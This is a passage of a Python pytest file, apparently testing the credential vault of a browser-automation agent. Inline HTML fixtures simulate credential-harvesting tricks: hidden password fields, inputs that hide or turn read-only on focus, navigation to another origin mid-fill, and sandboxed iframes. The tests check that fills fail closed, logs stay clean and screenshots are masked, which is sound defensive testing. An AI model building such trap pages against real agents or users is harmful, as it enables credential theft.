            <input name="password" type="password" style="display:none" />
            <input name="email" type="email" onfocus="this.style.display='none'" />
        </form>""",
        origin_b: """<form>
            <input name="full_name" type="text" />
            <input name="first_name" type="text" />
            <input name="username" type="text" />
        </form>""",
    }
    leaks: list[str] = []
    vault = _make_vault(origin_a)

    with capture_logs() as logs:
        async with NotteSession(headless=True, vault=vault) as session:
            await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
            _ = await session.window.page.goto(origin_a, wait_until="load")
            _ = await session.aobserve()

            # S20 & S21: Hidden password input and input hidden by its own `focus` handler stay empty.
            hidden_res = await session.aexecute(
                FormFillAction(value={"password": PASSWORD}),
                raise_on_failure=False,
            )
            assert hidden_res.success is False
            assert isinstance(hidden_res.exception, ActionExecutionError)
            assert await session.window.page.locator('input[name="password"]').input_value() == ""

            hide_on_focus_res = await session.aexecute(
                FormFillAction(value={"email": EMAIL}),
                raise_on_failure=False,
            )
            assert hide_on_focus_res.success is False
            assert isinstance(hide_on_focus_res.exception, ActionExecutionError)
            assert await session.window.page.locator('input[name="email"]').input_value() == ""

            # S18: A login value under a name key (`first_name`) is never resolved, so it can neither merge into
            # `full_name` nor be logged, and nothing is typed.
            name_key = await session.aexecute(
                FormFillAction(value={"first_name": USERNAME, "last_name": "Doe"}),
                raise_on_failure=False,
            )
            assert name_key.success is False
            assert isinstance(name_key.exception, FormFillCredentialKeyError)
            assert await session.window.page.locator('input[name="full_name"]').input_value() == ""
            assert await session.window.page.locator('input[name="first_name"]').input_value() == ""
            assert await session.window.page.locator('input[name="last_name"]').input_value() == ""

            # Origin verification still runs if navigation occurs before filling the login value under its own key.
            orig_find_field = FormFiller.find_field

            async def _nav_on_username(self: FormFiller, field_type: str) -> Locator | None:
                if field_type == "username":
                    _ = await self.page.goto(origin_b, wait_until="load")
                return await orig_find_field(self, field_type)

            monkeypatch.setattr(FormFiller, "find_field", _nav_on_username)
            blocked = await session.aexecute(
                FormFillAction(value={"username": USERNAME, "last_name": "Doe"}),
                raise_on_failure=False,
            )
            assert blocked.success is False
            assert isinstance(blocked.exception, CrossOriginCredentialError)
            assert blocked.exception.in_iframe is False
            assert await session.window.page.locator('input[name="full_name"]').input_value() == ""
            assert await session.window.page.locator('input[name="first_name"]').input_value() == ""
            assert await session.window.page.locator('input[name="username"]').input_value() == ""
    assert_no_secret(logs, ALL_SECRETS)


@pytest.mark.asyncio
@pytest.mark.parametrize("later", [False, True])
async def test_verified_fill_retries_masked_username_key_by_key_inside_verified_document(later: bool) -> None:
    """Diffrey #1: Masked login inputs that reject bulk writes fall back to document-bound key-by-key typing."""
    origin_a = "https://app.example.com/phone-login"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_a: f"""<body>
            <input id="phone" aria-label="Mobile number" />
            <input id="refuse-all" aria-label="Blocked" />
            <script>
                const phone = document.getElementById("phone");
                let kept = "";
                phone.addEventListener("keydown", (event) => {{
                    if (event.key.length === 1 && !/[0-9+]/.test(event.key)) event.preventDefault();
                }});
                phone.addEventListener("input", () => {{
                    const revert = () => {{ if (/^[0-9+]*$/.test(phone.value)) kept = phone.value; else phone.value = kept; }};
                    if ({"true" if later else "false"}) setTimeout(revert, 0); else revert();
                }});
                const refuseAll = document.getElementById("refuse-all");
                refuseAll.addEventListener("keydown", (event) => {{ if (event.key.length === 1) event.preventDefault(); }});
                refuseAll.addEventListener("input", () => {{ refuseAll.value = ""; }});
            </script>
        </body>""",
    }
    leaks: list[str] = []
    vault = CountingVault({origin_a: {"username": "415 555 0123"}})

    async with NotteSession(headless=True, vault=vault) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(origin_a, wait_until="load")

        ok = await session.aexecute(FillAction(selector="#phone", value=USERNAME), raise_on_failure=True)
        assert ok.success
        assert await session.window.page.locator("#phone").input_value() == "4155550123"

        rejected = await session.aexecute(FillAction(selector="#refuse-all", value=USERNAME), raise_on_failure=False)
        assert rejected.success is False
        assert isinstance(rejected.exception, TextNotKeptError)


@pytest.mark.asyncio
async def test_mfa_auto_submitting_otp_form_removal_on_final_digit_succeeds_but_early_removal_fails() -> None:
    """Diffrey #2: Auto-submitting OTP forms removing the form on the final digit succeed; early removal still fails."""
    origin_a = "https://app.example.com/otp-auto-submit"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_a: """<body>
            <div id="sync-wrap"><input id="otp-sync" type="text" /></div>
            <div id="async-wrap"><input id="otp-async" type="text" /></div>
            <div id="early-wrap"><input id="otp-early" type="text" /></div>
            <script>
                document.getElementById("otp-sync").addEventListener("input", (e) => {
                    if (e.target.value.length === 6) {
                        document.getElementById("sync-wrap").innerHTML = '<div id="sync-authed">Authenticated</div>';
                    }
                });
                document.getElementById("otp-async").addEventListener("input", (e) => {
                    if (e.target.value.length === 6) {
                        setTimeout(() => {
                            document.getElementById("async-wrap").innerHTML = '<div id="async-authed">Authenticated</div>';
                        }, 20);
                    }
                });
                document.getElementById("otp-early").addEventListener("input", (e) => {
                    if (e.target.value.length === 2) {
                        document.getElementById("early-wrap").innerHTML = '<div>Removed early</div>';
                    }
                });
            </script>
        </body>""",
    }
    leaks: list[str] = []
    vault = _make_vault(origin_a)

    async with NotteSession(headless=True, vault=vault) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(origin_a, wait_until="load")

        sync_ok = await session.aexecute(MultiFactorFillAction(selector="#otp-sync", value=MFA), raise_on_failure=True)
        assert sync_ok.success
        assert await session.window.page.locator("#sync-authed").text_content() == "Authenticated"

        async_ok = await session.aexecute(
            MultiFactorFillAction(selector="#otp-async", value=MFA), raise_on_failure=True
        )
        assert async_ok.success
        assert await session.window.page.locator("#async-authed").text_content() == "Authenticated"

        early_fail = await session.aexecute(
            MultiFactorFillAction(selector="#otp-early", value=MFA), raise_on_failure=False
        )
        assert early_fail.success is False
        assert isinstance(early_fail.exception, TextNotKeptError)


@pytest.mark.asyncio
async def test_verified_fill_follows_keyup_replacement_and_aria_label_placeholder_replacements() -> None:
    """Diffrey #3 & #4: Verified fills follow keyup replacements and aria-label/placeholder replacements without id/name."""
    origin_a = "https://app.example.com/replacements"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_a: """<body>
            <input id="f" name="email" />
            <button id="submit" disabled>Sign In</button>
            <div id="aria-wrap"><input type="password" aria-label="Password" /></div>
            <button id="aria-submit" disabled>Continue</button>
            <div id="ph-wrap"><input type="text" placeholder="Verification code" /></div>
            <script>
                document.getElementById("f").addEventListener("keyup", (event) => {
                    const next = event.target.cloneNode();
                    next.value = event.target.value;
                    next.addEventListener("blur", () => { document.getElementById("submit").disabled = false; });
                    event.target.replaceWith(next);
                    next.focus();
                }, { once: true });

                const ariaInput = document.querySelector('#aria-wrap input[aria-label="Password"]');
                ariaInput.addEventListener("input", (e) => {
                    const fresh = document.createElement("input");
                    fresh.type = "password";
                    fresh.setAttribute("aria-label", "Password");
                    fresh.value = e.target.value;
                    fresh.addEventListener("blur", () => { document.getElementById("aria-submit").disabled = false; });
                    e.target.replaceWith(fresh);
                    fresh.focus();
                });

                const phInput = document.querySelector('#ph-wrap input[placeholder="Verification code"]');
                phInput.addEventListener("input", (e) => {
                    if (e.target.value.length === 1) {
                        const fresh = document.createElement("input");
                        fresh.type = "text";
                        fresh.placeholder = "Verification code";
                        fresh.value = e.target.value;
                        e.target.replaceWith(fresh);
                        fresh.focus();
                    }
                });
            </script>
        </body>""",
    }
    leaks: list[str] = []
    vault = _make_vault(origin_a)

    async with NotteSession(headless=True, vault=vault) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(origin_a, wait_until="load")

        # Diffrey #3: replacement triggered by keyup receives blur and enables Sign In.
        keyup_ok = await session.aexecute(FillAction(selector="#f", value=EMAIL), raise_on_failure=True)
        assert keyup_ok.success
        assert await session.window.page.locator("#submit").is_enabled()
        assert await session.window.page.evaluate("() => document.activeElement?.id") == "f"

        # Diffrey #4: aria-label replacement without id or name retains password and fires blur.
        aria_ok = await session.aexecute(
            FillAction(selector='#aria-wrap input[aria-label="Password"]', value=PASSWORD),
            raise_on_failure=True,
        )
        assert aria_ok.success
        assert (
            await session.window.page.locator('#aria-wrap input[aria-label="Password"]').input_value()
            == SECRET_PASSWORD
        )
        assert await session.window.page.locator("#aria-submit").is_enabled()

        # Diffrey #4: placeholder replacement without id or name continues typing all 6 MFA digits.
        ph_ok = await session.aexecute(
            MultiFactorFillAction(selector='#ph-wrap input[placeholder="Verification code"]', value=MFA),
            raise_on_failure=True,
        )
        assert ph_ok.success
        otp_val = await session.window.page.locator('#ph-wrap input[placeholder="Verification code"]').input_value()
        assert len(otp_val) == 6 and otp_val.isdigit()


@pytest.mark.asyncio
async def test_verified_fill_emits_soft_keyboard_keyup_on_touch_page_and_key_code_on_desktop() -> None:
    """Diffrey #6: Verified fills emit mobile Unidentified:229 keyup on touch pages and real keyCode/code on desktop."""
    origin_a = "https://app.example.com/key-semantics"
    key_recorder = """<script>
        const keys = [];
        document.addEventListener("keyup", (event) => {
            keys.push([event.key, event.keyCode, event.code].join(":"));
            document.documentElement.dataset.keys = JSON.stringify(keys);
        }, true);
    </script>"""
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_a: f'<meta name="viewport" content="width=device-width, initial-scale=1"><input id="f" />{key_recorder}',
    }
    leaks: list[str] = []
    vault = _make_vault(origin_a)

    # Touch (mobile) session -> Unidentified:229 with empty code.
    async with NotteSession(headless=True, vault=vault) as phone:
        cdp = await phone.window.page.context.new_cdp_session(phone.window.page)
        _ = await cdp.send(  # pyright: ignore[reportUnknownMemberType, reportUnknownVariableType]
            "Emulation.setDeviceMetricsOverride",
            {"width": 412, "height": 915, "deviceScaleFactor": 2.625, "mobile": True},
        )
        _ = await cdp.send(  # pyright: ignore[reportUnknownMemberType, reportUnknownVariableType]
            "Emulation.setTouchEmulationEnabled",
            {"enabled": True, "maxTouchPoints": 5},
        )
        await phone.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await phone.window.page.goto(origin_a, wait_until="load")
        ok = await phone.aexecute(FillAction(selector="#f", value=USERNAME), raise_on_failure=True)
        assert ok.success
        keys: list[str] = await phone.window.page.evaluate(
            "() => JSON.parse(document.documentElement.dataset.keys || '[]')"
        )
        assert keys == ["Unidentified:229:"]

    # Desktop session -> last char of SECRET_USERNAME ('r') has keyCode 82 and KeyR.
    async with NotteSession(headless=True, vault=vault) as desktop:
        await desktop.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await desktop.window.page.goto(origin_a, wait_until="load")
        ok = await desktop.aexecute(FillAction(selector="#f", value=USERNAME), raise_on_failure=True)
        assert ok.success
        desktop_keys: list[str] = await desktop.window.page.evaluate(
            "() => JSON.parse(document.documentElement.dataset.keys || '[]')"
        )
        assert desktop_keys == ["r:82:KeyR"]


@pytest.mark.asyncio
async def test_fragmented_about_blank_and_srcdoc_same_origin_iframes_are_allowed() -> None:
    """Diffrey #7: Inherited-origin frames with URL fragments (`about:blank#...`, `about:srcdoc#...`) remain allowed."""
    origin_a = "https://app.example.com/portal"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_a: """<body>
            <iframe id="blank-frag" src="about:blank#login" width="300" height="100"></iframe>
            <iframe id="srcdoc-frag" srcdoc="<input id='sd-pw' type='password' /><script>location.hash='#step2';</script>" width="300" height="100"></iframe>
            <iframe id="sandbox-blank-frag" sandbox="allow-scripts" src="about:blank#trap" width="300" height="100"></iframe>
            <script>
                const bf = document.getElementById("blank-frag");
                bf.contentDocument.body.innerHTML = '<input id="bf-pw" type="password" />';
            </script>
        </body>""",
    }
    leaks: list[str] = []
    vault = _make_vault(origin_a)

    async with NotteSession(headless=True, vault=vault) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(origin_a, wait_until="load")

        bf_res = await session.aexecute(
            FillAction(
                selector=NodeSelectors(
                    css_selector="#bf-pw",
                    xpath_selector="",
                    in_iframe=True,
                    in_shadow_root=False,
                    iframe_parent_css_selectors=["#blank-frag"],
                ),
                value=PASSWORD,
            ),
            raise_on_failure=True,
        )
        assert bf_res.success
        assert await session.window.page.frame_locator("#blank-frag").locator("#bf-pw").input_value() == SECRET_PASSWORD

        sd_res = await session.aexecute(
            FillAction(
                selector=NodeSelectors(
                    css_selector="#sd-pw",
                    xpath_selector="",
                    in_iframe=True,
                    in_shadow_root=False,
                    iframe_parent_css_selectors=["#srcdoc-frag"],
                ),
                value=PASSWORD,
            ),
            raise_on_failure=True,
        )
        assert sd_res.success
        assert (
            await session.window.page.frame_locator("#srcdoc-frag").locator("#sd-pw").input_value() == SECRET_PASSWORD
        )

        # Sandboxed about:blank#trap still fails closed.
        sb_frame = next(f for f in session.window.page.frames if f.url.startswith("about:blank#trap"))
        await sb_frame.set_content('<input id="sb-pw" type="password" />')
        sb_res = await session.aexecute(
            FillAction(
                selector=NodeSelectors(
                    css_selector="#sb-pw",
                    xpath_selector="",
                    in_iframe=True,
                    in_shadow_root=False,
                    iframe_parent_css_selectors=["#sandbox-blank-frag"],
                ),
                value=PASSWORD,
            ),
            raise_on_failure=False,
        )
        assert sb_res.success is False
        assert isinstance(sb_res.exception, CrossOriginCredentialError)


@pytest.mark.asyncio
async def test_screenshot_mask_times_out_when_child_frame_stalls() -> None:
    """Diffrey #8: A stalled child frame times out masking cleanly rather than hanging or returning an unmasked image."""
    origin_a = "https://victim.example.com/"
    vault = _make_vault(origin_a)
    _ = await vault.get_credentials_async(origin_a)
    mask = VaultSecretsScreenshotMask(vault=vault, mask_timeout_s=0.05)

    class _ResponsiveLocator:
        async def evaluate_all(self, *_args: str) -> list[list[str | int | float]]:
            return [[SECRET_PASSWORD, 0, 0, 100, 20]]

        def nth(self, _index: int) -> _ResponsiveLocator:
            return self

    class _StalledLocator:
        async def evaluate_all(self, *_args: str) -> list[list[str]]:
            never: asyncio.Future[list[list[str]]] = asyncio.get_running_loop().create_future()
            return await never

    class _MainFrame:
        parent_frame = None

        def is_detached(self) -> bool:
            return False

        def locator(self, _selector: str) -> _ResponsiveLocator:
            return _ResponsiveLocator()

    class _StalledChildFrame:
        parent_frame = _MainFrame()

        def is_detached(self) -> bool:
            return False

        def locator(self, _selector: str) -> _StalledLocator:
            return _StalledLocator()

    class _PageWithStalledChild:
        frames = [_MainFrame(), _StalledChildFrame()]

    with pytest.raises(PlaywrightTimeoutError, match="Timed out masking vault secrets"):
        _ = await mask.mask(_PageWithStalledChild())  # pyright: ignore[reportArgumentType]


@pytest.mark.asyncio
async def test_readonly_on_focus_split_otp_clear_and_card_select_log_redaction() -> None:
    """Covers post-focus readonly recheck, all-touched split OTP box verification, and card select log redaction."""
    origin_a = "https://app.example.com/extra-guards"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_a: """<body>
            <input id="ro-on-focus" type="password" onfocus="this.readOnly = true" />
            <input id="split-0" type="text" maxlength="1" oninput="document.getElementById('split-1').focus()" />
            <input id="split-1" type="text" maxlength="1"
                   oninput="document.getElementById('split-0').value = ''; document.getElementById('split-2').focus()" />
            <input id="split-2" type="text" maxlength="1" oninput="document.getElementById('split-3').focus()" />
            <input id="split-3" type="text" maxlength="1" oninput="document.getElementById('split-4').focus()" />
            <input id="split-4" type="text" maxlength="1" oninput="document.getElementById('split-5').focus()" />
            <input id="split-5" type="text" maxlength="1" />
            <form><select name="cc_exp" autocomplete="cc-exp"><option value="01/29">01/29</option></select></form>
        </body>""",
    }
    leaks: list[str] = []
    vault = _make_vault(origin_a)

    with capture_logs() as logs:
        async with NotteSession(headless=True, vault=vault) as session:
            await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
            _ = await session.window.page.goto(origin_a, wait_until="load")

            # Becoming readOnly inside `focus` must abort before setting the password.
            ro_res = await session.aexecute(FillAction(selector="#ro-on-focus", value=PASSWORD), raise_on_failure=False)
            assert ro_res.success is False
            assert isinstance(ro_res.exception, ActionExecutionError)
            assert await session.window.page.locator("#ro-on-focus").input_value() == ""

            # Clearing an earlier split OTP box after its immediate check must fail overall retention.
            split_res = await session.aexecute(
                MultiFactorFillAction(selector="#split-0", value=MFA), raise_on_failure=False
            )
            assert split_res.success is False
            assert isinstance(split_res.exception, TextNotKeptError)

            # Protected card select no-match must not echo the card expiration into logs.
            card_sel_res = await session.aexecute(
                FormFillAction(value={"cc_exp": CARD_EXPIRATION}), raise_on_failure=False
            )
            assert card_sel_res.success is False
    assert_no_secret(logs, ALL_SECRETS)


@pytest.mark.asyncio
async def test_sol_r11_keydown_mutation_ambiguous_otp_same_name_boxes_unfocused_keyup_and_shadow_composed() -> None:
    """S22-S27: Covers post-keydown revalidation, canceled/ambiguous final OTP removal, same-name OTP boxes,
    unfocused keyup replacement change event, and composed keyboard events crossing a shadow root."""
    origin_a = "https://app.example.com/sol-r11"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_a: """<body>
            <!-- S22: keydown makes input readOnly before value write -->
            <input id="ro-on-keydown" type="password" />
            <!-- S23 & S29: canceled final keydown, ambiguous replacement, and reparented OTP box -->
            <div id="cancel-otp-wrap"><input id="cancel-otp" type="text" /></div>
            <div id="ambig-otp-wrap"><input id="ambig-otp" type="text" /></div>
            <div id="reparent-otp-host"></div>
            <div id="reparent-keyup-host"></div>
            <!-- S24: split OTP boxes with IDENTICAL name="otp" where box 2 clears box 1 -->
            <div id="same-name-otp">
                <input name="otp" type="text" maxlength="1" data-idx="0" />
                <input name="otp" type="text" maxlength="1" data-idx="1" />
                <input name="otp" type="text" maxlength="1" data-idx="2" />
                <input name="otp" type="text" maxlength="1" data-idx="3" />
                <input name="otp" type="text" maxlength="1" data-idx="4" />
                <input name="otp" type="text" maxlength="1" data-idx="5" />
            </div>
            <!-- S25: keyup replaces input WITHOUT focusing replacement; change must still fire -->
            <div id="unfocused-wrap"><input id="unfocused-keyup" name="email" type="email" /></div>
            <div id="unfocused-status" data-changed="false"></div>
            <!-- S27: masked phone input inside shadow root with keydown cancellation listener on document -->
            <div id="shadow-mask-host"></div>
            <div id="outer-keyup-status" data-seen="false"></div>
            <script>
                document.getElementById("ro-on-keydown").addEventListener("keydown", (e) => {
                    e.target.readOnly = true;
                });
                let cancelCount = 0;
                document.getElementById("cancel-otp").addEventListener("keydown", (e) => {
                    cancelCount += 1;
                    if (cancelCount === 6) {
                        e.preventDefault();
                        e.target.remove();
                    }
                });
                document.getElementById("ambig-otp").addEventListener("input", (e) => {
                    if (e.target.value.length === 6) {
                        const a = document.createElement("input");
                        a.id = "ambig-otp";
                        a.type = "text";
                        a.value = e.target.value;
                        const b = document.createElement("input");
                        b.id = "ambig-otp";
                        b.type = "text";
                        b.value = e.target.value;
                        e.target.replaceWith(a, b);
                    }
                });
                const reparentRoot = document.getElementById("reparent-otp-host").attachShadow({ mode: "open" });
                reparentRoot.innerHTML = '<input id="move-otp" type="text" />';
                reparentRoot.getElementById("move-otp").addEventListener("input", (e) => {
                    if (e.target.value.length === 6) {
                        document.body.appendChild(e.target);
                    }
                });
                const reparentKeyupRoot = document.getElementById("reparent-keyup-host").attachShadow({ mode: "open" });
                reparentKeyupRoot.innerHTML = '<input id="move-keyup-otp" type="text" />';
                reparentKeyupRoot.getElementById("move-keyup-otp").addEventListener("input", (e) => {
                    if (e.target.value.length === 6) {
                        const fresh = document.createElement("input");
                        fresh.id = "move-keyup-otp";
                        fresh.type = "text";
                        fresh.value = e.target.value;
                        fresh.addEventListener("keyup", () => {
                            document.body.appendChild(fresh);
                        });
                        e.target.replaceWith(fresh);
                    }
                });
                const sameBoxes = [...document.querySelectorAll('#same-name-otp input[name="otp"]')];
                sameBoxes.forEach((box, idx) => {
                    box.addEventListener("input", () => {
                        if (idx === 1) sameBoxes[0].value = "";
                        if (idx + 1 < sameBoxes.length) sameBoxes[idx + 1].focus();
                    });
                });
                document.getElementById("unfocused-keyup").addEventListener("keyup", (e) => {
                    const next = e.target.cloneNode();
                    next.value = e.target.value;
                    next.addEventListener("change", () => {
                        document.getElementById("unfocused-status").dataset.changed = "true";
                    });
                    e.target.replaceWith(next);
                    // Intentionally do NOT focus `next`.
                }, { once: true });

                const shadowHost = document.getElementById("shadow-mask-host");
                const shadowRoot = shadowHost.attachShadow({ mode: "open" });
                shadowRoot.innerHTML = '<input id="shadow-phone" aria-label="Shadow phone" />';
                const shadowPhone = shadowRoot.getElementById("shadow-phone");
                let shadowKept = "";
                document.addEventListener("keydown", (event) => {
                    if (event.composedPath().includes(shadowPhone) && event.key.length === 1 && !/[0-9+]/.test(event.key)) {
                        event.preventDefault();
                    }
                }, true);
                document.addEventListener("keyup", (event) => {
                    if (event.composedPath().includes(shadowPhone)) {
                        document.getElementById("outer-keyup-status").dataset.seen = "true";
                    }
                }, true);
                shadowPhone.addEventListener("input", () => {
                    if (/^[0-9+]*$/.test(shadowPhone.value)) shadowKept = shadowPhone.value;
                    else shadowPhone.value = shadowKept;
                });
            </script>
        </body>""",
    }
    leaks: list[str] = []
    vault = CountingVault(
        {
            origin_a: {
                "email": SECRET_EMAIL,
                "username": "415 555 0123",
                "password": SECRET_PASSWORD,
                "mfa_secret": MFA_SECRET,
            }
        }
    )

    async with NotteSession(headless=True, vault=vault) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(origin_a, wait_until="load")

        # S22: Making input readOnly inside `keydown` aborts before writing any character.
        ro_kd = await session.aexecute(
            FallbackFillAction(selector="#ro-on-keydown", value=PASSWORD), raise_on_failure=False
        )
        assert ro_kd.success is False
        assert isinstance(ro_kd.exception, ActionExecutionError)
        assert await session.window.page.locator("#ro-on-keydown").input_value() == ""

        # S23 & S29: Canceled final keydown, ambiguous replacement, and reparented OTP box must all fail.
        cancel_otp = await session.aexecute(
            MultiFactorFillAction(selector="#cancel-otp", value=MFA), raise_on_failure=False
        )
        assert cancel_otp.success is False
        assert isinstance(cancel_otp.exception, TextNotKeptError)

        ambig_otp = await session.aexecute(
            MultiFactorFillAction(selector="#ambig-otp", value=MFA), raise_on_failure=False
        )
        assert ambig_otp.success is False
        assert isinstance(ambig_otp.exception, TextNotKeptError)

        reparent_otp = await session.aexecute(
            MultiFactorFillAction(selector="#reparent-otp-host >> #move-otp", value=MFA), raise_on_failure=False
        )
        assert reparent_otp.success is False
        assert isinstance(reparent_otp.exception, TextNotKeptError)

        reparent_keyup_otp = await session.aexecute(
            MultiFactorFillAction(selector="#reparent-keyup-host >> #move-keyup-otp", value=MFA), raise_on_failure=False
        )
        assert reparent_keyup_otp.success is False
        assert isinstance(reparent_keyup_otp.exception, TextNotKeptError)

        # S24: Split OTP boxes sharing identical `name="otp"` must not collide; clearing box 0 must fail.
        same_name_otp = await session.aexecute(
            MultiFactorFillAction(selector='#same-name-otp input[data-idx="0"]', value=MFA), raise_on_failure=False
        )
        assert same_name_otp.success is False
        assert isinstance(same_name_otp.exception, TextNotKeptError)

        # S25: Unfocused replacement created during keyup still receives `change`.
        unfocused_ok = await session.aexecute(
            FillAction(selector="#unfocused-keyup", value=EMAIL), raise_on_failure=True
        )
        assert unfocused_ok.success
        assert await session.window.page.locator("#unfocused-status").get_attribute("data-changed") == "true"

        # S27: Outer document listener cancels non-digits via composed keydown and receives composed keyup.
        shadow_ok = await session.aexecute(
            FillAction(selector="#shadow-mask-host >> #shadow-phone", value=USERNAME), raise_on_failure=True
        )
        assert shadow_ok.success
        assert await session.window.page.locator("#shadow-mask-host >> #shadow-phone").input_value() == "4155550123"
        assert await session.window.page.locator("#outer-keyup-status").get_attribute("data-seen") == "true"


@pytest.mark.asyncio
async def test_mfa_split_otp_widget_handling_digits_in_prevent_default_keydown_succeeds() -> None:
    """Diffrey R2 #1: Split OTP widgets that call preventDefault(), set the digit themselves, and advance focus pass."""
    origin_a = "https://app.example.com/keydown-otp"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_a: """<body>
            <div id="kd-otp">
                <input id="kd-0" type="text" maxlength="1" />
                <input id="kd-1" type="text" maxlength="1" />
                <input id="kd-2" type="text" maxlength="1" />
                <input id="kd-3" type="text" maxlength="1" />
                <input id="kd-4" type="text" maxlength="1" />
                <input id="kd-5" type="text" maxlength="1" />
            </div>
            <script>
                const boxes = [...document.querySelectorAll('#kd-otp input')];
                boxes.forEach((box, idx) => {
                    box.addEventListener("keydown", (event) => {
                        if (/^[0-9]$/.test(event.key)) {
                            event.preventDefault();
                            box.value = event.key;
                            if (idx + 1 < boxes.length) boxes[idx + 1].focus();
                        }
                    });
                });
            </script>
        </body>""",
    }
    leaks: list[str] = []
    vault = _make_vault(origin_a)

    async with NotteSession(headless=True, vault=vault) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(origin_a, wait_until="load")

        ok = await session.aexecute(MultiFactorFillAction(selector="#kd-0", value=MFA), raise_on_failure=True)
        assert ok.success
        digits = [await session.window.page.locator(f"#kd-{i}").input_value() for i in range(6)]
        assert all(len(d) == 1 and d.isdigit() for d in digits)


def test_normalize_origin_handles_browser_compatible_unicode_hosts() -> None:
    """Unicode hostnames with underscores normalize identically to their punycode browser origin."""
    assert normalize_origin("https://bücher_shop.de/login") == "https://xn--bcher_shop-9db.de"
    assert normalize_origin("https://xn--bcher_shop-9db.de/login") == "https://xn--bcher_shop-9db.de"
    vault = _make_vault("https://victim.example.com/")
    vault.allow_iframe_origin("https://bücher_shop.de/frame")
    assert is_allowed_credential_frame(
        "https://victim.example.com/",
        "https://xn--bcher_shop-9db.de",
        vault.allowed_iframe_origins,
    )


@pytest.mark.asyncio
async def test_screenshot_mask_paints_real_pixels_leaves_dom_clean_and_fails_closed_on_shift() -> None:
    """Pixel masking covers transformed inputs and bordered scaled cross-origin iframes, and fails closed on shifts."""
    from io import BytesIO

    from PIL import Image

    origin_a = "https://victim.example.com/mask-shift"
    origin_child = "https://child.test/scaled-frame"
    origin_late = "https://victim.example.com/late-secret"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_a: f"""<body style="margin:0;background:#ffffff;">
            <div id="container" style="display:flex;flex-direction:column;gap:16px;padding:16px;">
                <input id="pw" type="password" value="{SECRET_PASSWORD}" style="width:180px;height:36px;background:#00ff00;border:0;transform:scale(1.2);transform-origin:0 0;" />
                <input id="other" type="text" value="public" style="width:180px;height:36px;background:#0000ff;color:#0000ff;border:0;" />
            </div>
            <iframe id="scaled-child" src="{origin_child}" style="margin:16px;border:15px solid #000;padding:10px;width:200px;height:80px;transform:scale(1.5);transform-origin:0 0;"></iframe>
        </body>""",
        origin_child: f"""<body style="margin:0;background:#ffffff;">
            <input id="child-pw" type="password" value="{SECRET_PASSWORD}" style="margin:10px;width:120px;height:30px;background:#00ff00;border:0;" />
        </body>""",
        origin_late: '<body style="margin:0;background:#ffffff;"><div id="late-host"></div></body>',
    }
    leaks: list[str] = []
    vault = _make_vault(origin_a)
    _ = await vault.get_credentials_async(origin_a)
    mask = VaultSecretsScreenshotMask(vault=vault)

    def _count_color(raw: bytes, target: tuple[int, int, int]) -> int:
        with Image.open(BytesIO(raw)) as img:
            rgb = img.convert("RGB")
            colors = rgb.getcolors(maxcolors=rgb.width * rgb.height)
            assert colors is not None
            return sum(count for count, px in colors if px == target)

    async with NotteSession(headless=True, vault=vault) as session:
        page = session.window.page
        await page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await page.goto(origin_a, wait_until="load")

        # 1. Read-only mask() leaves zero custom attributes on the DOM.
        attrs_before: list[str] = await page.locator("#pw").evaluate("el => el.getAttributeNames()")
        masked_locators = await mask.mask(page)
        assert len(masked_locators) == 2
        assert await page.locator("#pw").evaluate("el => el.getAttributeNames()") == attrs_before

        # 2. Real PNG capture masks BOTH scaled main-frame #pw AND bordered, padded, 1.5x-scaled cross-origin #child-pw
        #    (zero green #00ff00 pixels remain anywhere), while leaving non-secret #other (#0000ff) visible.
        real_shot = await mask.capture(page, lambda locators: page.screenshot(mask=locators, type="png"))
        assert _count_color(real_shot, (0, 255, 0)) == 0
        assert _count_color(real_shot, (255, 0, 255)) > 10000
        assert _count_color(real_shot, (0, 0, 255)) > 1000
        assert await page.locator("#pw").evaluate("el => el.getAttributeNames()") == attrs_before

        # 3. Shifting #pw mid-capture fails closed; retrying on the settled DOM masks shifted #pw with zero green left.
        async def _take_after_shift(locators: list[Locator]) -> bytes:
            await page.evaluate(
                """() => {
                    const extra = document.createElement('input');
                    extra.id = 'inserted-before';
                    extra.value = 'public';
                    extra.style.cssText = 'width:180px;height:36px;background:#ffff00;border:0;';
                    const container = document.getElementById('container');
                    container.insertBefore(extra, container.firstChild);
                }"""
            )
            return await page.screenshot(mask=locators, type="png")

        with pytest.raises(Error, match="layout changed during screenshot capture"):
            _ = await mask.capture(page, _take_after_shift)

        retried_shift_shot = await mask.capture(page, lambda locators: page.screenshot(mask=locators, type="png"))
        assert _count_color(retried_shift_shot, (0, 255, 0)) == 0
        assert _count_color(retried_shift_shot, (255, 255, 0)) > 1000

        # 4. Rerendering #pw into a new element mid-capture fails closed; retrying masks the replacement cleanly.
        async def _take_after_rerender(locators: list[Locator]) -> bytes:
            await page.evaluate(
                """(secret) => {
                    const oldPw = document.getElementById('pw');
                    if (oldPw) oldPw.remove();
                    const clone = document.createElement('input');
                    clone.id = 'pw-rerendered';
                    clone.type = 'password';
                    clone.value = secret;
                    clone.style.cssText = 'width:180px;height:36px;background:#00ff00;border:0;';
                    document.getElementById('container').appendChild(clone);
                }""",
                SECRET_PASSWORD,
            )
            return await page.screenshot(mask=locators, type="png")

